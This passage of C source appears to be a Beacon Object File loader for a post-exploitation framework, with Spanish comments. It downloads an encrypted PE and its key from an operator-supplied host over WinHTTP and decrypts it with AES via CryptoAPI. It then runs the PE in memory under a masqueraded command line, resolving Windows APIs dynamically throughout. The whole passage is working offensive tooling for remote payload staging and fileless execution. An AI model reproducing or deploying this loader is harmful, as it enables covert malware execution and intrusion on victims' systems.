        if (!pszOutBuffer) {
            BeaconPrintf(CALLBACK_ERROR, "[-] GetData: VirtualAlloc failed for buffer\n");
            break;
        }

        DWORD dwDownloaded = 0;
        if (!pWinHttpReadData_fn(hRequest, pszOutBuffer, dwSize, &dwDownloaded)) {
            BeaconPrintf(CALLBACK_ERROR, "[-] GetData: WinHttpReadData failed\n");
            pVirtualFree_fn(pszOutBuffer, 0, MEM_RELEASE);
            break;
        }

        if (buffer_size + dwDownloaded > buffer_capacity) {
            size_t new_capacity = (buffer_size + dwDownloaded) * 2;
            unsigned char* new_buffer = (unsigned char*)pVirtualAlloc_fn(NULL, new_capacity, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
            if (!new_buffer) {
                BeaconPrintf(CALLBACK_ERROR, "[-] GetData: VirtualAlloc realloc failed\n");
                pVirtualFree_fn(pszOutBuffer, 0, MEM_RELEASE);
                break;
            }
            if (buffer) {
                my_memcpy(new_buffer, buffer, buffer_size);
                pVirtualFree_fn(buffer, 0, MEM_RELEASE);
            }
            buffer = new_buffer;
            buffer_capacity = new_capacity;
        }

        my_memcpy(buffer + buffer_size, pszOutBuffer, dwDownloaded);
        buffer_size += dwDownloaded;
        pVirtualFree_fn(pszOutBuffer, 0, MEM_RELEASE);
        dwSize = 0;
    }

    if (buffer_size == 0) {
        BeaconPrintf(CALLBACK_ERROR, "[-] GetData: No data downloaded\n");
    } else {
        data.data = pVirtualAlloc_fn(NULL, buffer_size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (data.data) {
            my_memcpy(data.data, buffer, buffer_size);
            data.len = buffer_size;
            BeaconPrintf(CALLBACK_OUTPUT, "[+] GetData: Descargado: %zu bytes\n", buffer_size);
        }
    }

    if (buffer) pVirtualFree_fn(buffer, 0, MEM_RELEASE);
    pWinHttpCloseHandle_fn(hRequest);
    pWinHttpCloseHandle_fn(hConnect);
    pWinHttpCloseHandle_fn(hSession);

cleanup_dll:
    // Liberar winhttp.dll
    if (hKernel32) {
        typedef BOOL (WINAPI *pFreeLibrary)(HMODULE);
        pFreeLibrary pFreeLibrary_fn = (pFreeLibrary)pGetProcAddress(hKernel32, "FreeLibrary");
        if (pFreeLibrary_fn) {
            pFreeLibrary_fn(hWinHttp);
        }
    }

    return data;
}

// ================================
// AES DECRYPT
// ================================
void DecryptAES(char* shellcode, DWORD shellcodeLen, char* key, DWORD keyLen) {
    HMODULE (WINAPI *pLoadLibraryA)(LPCSTR) = (HMODULE(WINAPI*)(LPCSTR))__imp_LoadLibraryA;
    FARPROC (WINAPI *pGetProcAddress)(HMODULE, LPCSTR) = (FARPROC(WINAPI*)(HMODULE, LPCSTR))__imp_GetProcAddress;

    HMODULE hAdvapi32 = pLoadLibraryA("advapi32.dll");
    if (!hAdvapi32) {
        BeaconPrintf(CALLBACK_ERROR, "[-] No se pudo cargar advapi32.dll\n");
        return;
    }

    typedef BOOL (WINAPI *pCryptAcquireContextW)(HCRYPTPROV*, LPCWSTR, LPCWSTR, DWORD, DWORD);
    typedef BOOL (WINAPI *pCryptCreateHash)(HCRYPTPROV, DWORD, HCRYPTKEY, DWORD, HCRYPTHASH*);
    typedef BOOL (WINAPI *pCryptHashData)(HCRYPTHASH, BYTE*, DWORD, DWORD);
    typedef BOOL (WINAPI *pCryptDeriveKey)(HCRYPTPROV, DWORD, HCRYPTHASH, DWORD, HCRYPTKEY*);
    typedef BOOL (WINAPI *pCryptDecrypt)(HCRYPTKEY, HCRYPTHASH, BOOL, DWORD, BYTE*, DWORD*);
    typedef BOOL (WINAPI *pCryptDestroyKey)(HCRYPTKEY);
    typedef BOOL (WINAPI *pCryptDestroyHash)(HCRYPTHASH);
    typedef BOOL (WINAPI *pCryptReleaseContext)(HCRYPTPROV, DWORD);

    pCryptAcquireContextW pCryptAcquireContextW_fn = (pCryptAcquireContextW)pGetProcAddress(hAdvapi32, "CryptAcquireContextW");
    pCryptCreateHash pCryptCreateHash_fn = (pCryptCreateHash)pGetProcAddress(hAdvapi32, "CryptCreateHash");
    pCryptHashData pCryptHashData_fn = (pCryptHashData)pGetProcAddress(hAdvapi32, "CryptHashData");
    pCryptDeriveKey pCryptDeriveKey_fn = (pCryptDeriveKey)pGetProcAddress(hAdvapi32, "CryptDeriveKey");
    pCryptDecrypt pCryptDecrypt_fn = (pCryptDecrypt)pGetProcAddress(hAdvapi32, "CryptDecrypt");
    pCryptDestroyKey pCryptDestroyKey_fn = (pCryptDestroyKey)pGetProcAddress(hAdvapi32, "CryptDestroyKey");
    pCryptDestroyHash pCryptDestroyHash_fn = (pCryptDestroyHash)pGetProcAddress(hAdvapi32, "CryptDestroyHash");
    pCryptReleaseContext pCryptReleaseContext_fn = (pCryptReleaseContext)pGetProcAddress(hAdvapi32, "CryptReleaseContext");

    if (!pCryptAcquireContextW_fn || !pCryptCreateHash_fn || !pCryptHashData_fn || !pCryptDeriveKey_fn ||
        !pCryptDecrypt_fn || !pCryptDestroyKey_fn || !pCryptDestroyHash_fn || !pCryptReleaseContext_fn) {
        BeaconPrintf(CALLBACK_ERROR, "[-] No se pudieron resolver funciones de advapi32\n");
        return;
    }

    HCRYPTPROV hProv = 0;
    HCRYPTHASH hHash = 0;
    HCRYPTKEY hKey = 0;

    if (!pCryptAcquireContextW_fn(&hProv, NULL, NULL, PROV_RSA_AES, CRYPT_VERIFYCONTEXT)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] CryptAcquireContextW failed\n");
        return;
    }
    if (!pCryptCreateHash_fn(hProv, CALG_SHA_256, 0, 0, &hHash)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] CryptCreateHash failed\n");
        goto cleanup;
    }
    if (!pCryptHashData_fn(hHash, (BYTE*)key, keyLen, 0)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] CryptHashData failed\n");
        goto cleanup;
    }
    if (!pCryptDeriveKey_fn(hProv, CALG_AES_256, hHash, 0, &hKey)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] CryptDeriveKey failed\n");
        goto cleanup;
    }
    if (!pCryptDecrypt_fn(hKey, 0, FALSE, 0, (BYTE*)shellcode, &shellcodeLen)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] CryptDecrypt failed\n");
        goto cleanup;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[+] Decryption successful\n");

cleanup:
    if (hKey) pCryptDestroyKey_fn(hKey);
    if (hHash) pCryptDestroyHash_fn(hHash);
    if (hProv) pCryptReleaseContext_fn(hProv, 0);
}

// ================================
// FUNCIÓN PRINCIPAL BOF
// ================================
void go(char *args, int alen) {
    BeaconPrintf(CALLBACK_OUTPUT, "[+] Iniciando loader BOF Args=%.*s\n", alen, args);

    char host[64]   = {0};
    int  port       = 0;
    char pe[64]     = {0};
    char keyfile[64]= {0};

    ParseArgs(args, alen, host, &port, pe, keyfile);
    BeaconPrintf(CALLBACK_OUTPUT, "[+] Parsed: %s:%d/%s/%s\n", host, port, pe, keyfile);
    HMODULE (WINAPI *pLoadLibraryA)(LPCSTR) = (HMODULE(WINAPI*)(LPCSTR))__imp_LoadLibraryA;
    FARPROC (WINAPI *pGetProcAddress)(HMODULE, LPCSTR) = (FARPROC(WINAPI*)(HMODULE, LPCSTR))__imp_GetProcAddress;

    HMODULE hKernel32 = pLoadLibraryA("kernel32.dll");
    if (!hKernel32) {
        BeaconPrintf(CALLBACK_ERROR, "[-] No se pudo cargar kernel32.dll\n");
        return;
    }


    typedef int (WINAPI *pMultiByteToWideChar)(UINT, DWORD, LPCSTR, int, LPWSTR, int);
    typedef LPVOID (WINAPI *pVirtualAlloc_t)(LPVOID, SIZE_T, DWORD, DWORD);
    typedef BOOL (WINAPI *pVirtualFree_t)(LPVOID, SIZE_T, DWORD);

    pMultiByteToWideChar pMultiByteToWideChar_fn = (pMultiByteToWideChar)pGetProcAddress(hKernel32, "MultiByteToWideChar");
    pVirtualAlloc_t pVirtualAlloc_fn = (pVirtualAlloc_t)pGetProcAddress(hKernel32, "VirtualAlloc");
    pVirtualFree_t pVirtualFree_fn = (pVirtualFree_t)pGetProcAddress(hKernel32, "VirtualFree");

    if (!pMultiByteToWideChar_fn || !pVirtualAlloc_fn || !pVirtualFree_fn) {
        BeaconPrintf(CALLBACK_ERROR, "[-] No se pudieron resolver funciones de kernel32\n");
        return;
    }

    wchar_t* whost = NULL;
    wchar_t* wpe = NULL;
    wchar_t* wkey = NULL;
    DATA PE = {0};
    DATA keyData = {0};

    // Convertir host
    int len = pMultiByteToWideChar_fn(CP_UTF8, 0, host, -1, NULL, 0);
    if (len <= 0) goto cleanup;
    whost = (wchar_t*)pVirtualAlloc_fn(NULL, (size_t)len * sizeof(wchar_t), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!whost) goto cleanup;
    if (pMultiByteToWideChar_fn(CP_UTF8, 0, host, -1, whost, len) == 0) goto cleanup;

    // Convertir pe
    len = pMultiByteToWideChar_fn(CP_UTF8, 0, pe, -1, NULL, 0);
    if (len <= 0) goto cleanup;
    wpe = (wchar_t*)pVirtualAlloc_fn(NULL, (size_t)len * sizeof(wchar_t), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!wpe) goto cleanup;
    if (pMultiByteToWideChar_fn(CP_UTF8, 0, pe, -1, wpe, len) == 0) goto cleanup;

    // Convertir keyfile
    len = pMultiByteToWideChar_fn(CP_UTF8, 0, keyfile, -1, NULL, 0);
    if (len <= 0) goto cleanup;
    wkey = (wchar_t*)pVirtualAlloc_fn(NULL, (size_t)len * sizeof(wchar_t), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!wkey) goto cleanup;
    if (pMultiByteToWideChar_fn(CP_UTF8, 0, keyfile, -1, wkey, len) == 0) goto cleanup;

    BeaconPrintf(CALLBACK_OUTPUT, "\n[+] Descargando PE cifrado de %s:%d/%s\n", host, port, pe);
    PE = GetData(whost, port, wpe, pVirtualAlloc_fn, pVirtualFree_fn);
    if (!PE.data || PE.len == 0) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Error al descargar el PE cifrado\n");
        goto cleanup;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "\n[+] Descargando clave de %s:%d/%s\n", host, port, keyfile);
    keyData = GetData(whost, port, wkey, pVirtualAlloc_fn, pVirtualFree_fn);
    if (!keyData.data || keyData.len == 0) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Error al descargar la clave\n");
        goto cleanup;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "\n[+] PE: %p (%zu bytes) | Clave: %p (%zu bytes)\n", PE.data, PE.len, keyData.data, keyData.len);
    BeaconPrintf(CALLBACK_OUTPUT, "\n[+] Desencriptando PE...\n");

    DecryptAES((char*)PE.data, (DWORD)PE.len, (char*)keyData.data, (DWORD)keyData.len);

    sz_masqCmd_Ansi = "whatEver";
    BeaconPrintf(CALLBACK_OUTPUT, "\n[+] Cargando y ejecutando PE...\n");
    PELoader((char*)PE.data, (DWORD)PE.len);

    BeaconPrintf(CALLBACK_OUTPUT, "\n[+] Finalizado\n");

cleanup:
    if (whost) pVirtualFree_fn(whost, 0, MEM_RELEASE);
    if (wpe) pVirtualFree_fn(wpe, 0, MEM_RELEASE);
    if (wkey) pVirtualFree_fn(wkey, 0, MEM_RELEASE);
    if (PE.data) pVirtualFree_fn(PE.data, 0, MEM_RELEASE);
    if (keyData.data) pVirtualFree_fn(keyData.data, 0, MEM_RELEASE);
}
